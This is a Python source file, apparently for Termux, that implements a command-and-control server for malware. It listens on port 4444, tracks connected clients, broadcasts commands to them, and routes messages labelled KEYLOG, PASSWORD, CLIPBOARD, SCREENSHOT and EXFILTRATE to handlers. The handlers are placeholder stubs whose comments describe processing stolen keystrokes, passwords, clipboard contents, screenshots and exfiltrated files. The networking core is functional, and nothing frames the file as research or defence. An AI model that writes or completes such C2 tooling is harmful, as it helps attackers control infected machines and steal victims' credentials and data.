#!/data/data/com.termux/files/usr/bin/python3
import socket
import threading
import os
import json
from datetime import datetime

class C2Server:
    def __init__(self, host='0.0.0.0', port=4444):
        self.host = host
        self.port = port
        self.clients = []
        self.data_log = []
        self.commands = []
        self.running = True
        self.dashboard = None
        
    def set_dashboard(self, dashboard):
        """Set the dashboard instance for data sharing"""
        self.dashboard = dashboard
        
    def send_command(self, command):
        """Send command to all connected clients"""
        for client in self.clients:
            try:
                client_socket = client['socket']
                client_socket.send(json.dumps(command).encode('utf-8'))
                print(f"📤 Command sent to {client['address']}: {command}")
            except Exception as e:
                print(f"❌ Error sending command to {client['address']}: {e}")
    
    def start(self):
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((self.host, self.port))
        server_socket.listen(5)
        
        print(f"🖥️ C2 Server running on {self.host}:{self.port}")
        print("📡 Waiting for connections...")
        
        while self.running:
            try:
                client_socket, client_address = server_socket.accept()
                print(f"🔗 Connected to {client_address}")
                self.clients.append({
                    'socket': client_socket,
                    'address': client_address,
                    'connected_at': datetime.now().isoformat()
                })
                
                # Start a thread to handle the client
                client_thread = threading.Thread(target=self.handle_client, args=(client_socket, client_address))
                client_thread.daemon = True
                client_thread.start()
                
            except Exception as e:
                print(f"❌ Error: {e}")
                break
        
        server_socket.close()
        
    def handle_client(self, client_socket, client_address):
        try:
            while self.running:
                data = client_socket.recv(4096)
                if data:
                    command = data.decode('utf-8').strip()
                    print(f"📥 Received from {client_address}: {command}")
                    
                    # Process command
                    if command == "KEYLOG":
                        self.process_keylog(client_socket)
                    elif command == "PASSWORD":
                        self.process_password(client_socket)
                    elif command == "CLIPBOARD":
                        self.process_clipboard(client_socket)
                    elif command == "SCREENSHOT":
                        self.process_screenshot(client_socket)
                    elif command == "EXFILTRATE":
                        self.process_exfiltrate(client_socket)
                    elif command == "STATUS":
                        self.send_status(client_socket)
                    elif command == "QUIT":
                        print(f"👋 Client {client_address} disconnected")
                        break
                    else:
                        print(f"📤 Sending response to {client_address}")
                        client_socket.send(f"✅ Command received: {command}".encode('utf-8'))
                        
        except Exception as e:
            print(f"❌ Error handling client {client_address}: {e}")
        finally:
            client_socket.close()
            if client_socket in [c['socket'] for c in self.clients]:
                self.clients = [c for c in self.clients if c['socket'] != client_socket]
    
    def process_keylog(self, client_socket):
        print("🔑 Processing keylog data...")
        # In a real implementation, this would process keylogger data
        client_socket.send("✅ Keylog data processed".encode('utf-8'))
        
    def process_password(self, client_socket):
        print("🔑 Processing password data...")
        # In a real implementation, this would process password sniffer data
        client_socket.send("✅ Password data processed".encode('utf-8'))
        
    def process_clipboard(self, client_socket):
        print("📋 Processing clipboard data...")
        # In a real implementation, this would process clipboard sniffer data
        client_socket.send("✅ Clipboard data processed".encode('utf-8'))
        
    def process_screenshot(self, client_socket):
        print("📸 Processing screenshot data...")
        # In a real implementation, this would process screenshot capture data
        client_socket.send("✅ Screenshot data processed".encode('utf-8'))
        
    def process_exfiltrate(self, client_socket):
        print("📁 Processing exfiltration data...")
        # In a real implementation, this would process file exfiltration data
        client_socket.send("✅ Exfiltration data processed".encode('utf-8'))
        
    def send_status(self, client_socket):
        status = {
            "clients": len(self.clients),
            "data_log": len(self.data_log),
            "timestamp": datetime.now().isoformat()
        }
        client_socket.send(json.dumps(status).encode('utf-8'))

if __name__ == "__main__":
    c2 = C2Server()
    c2.start()
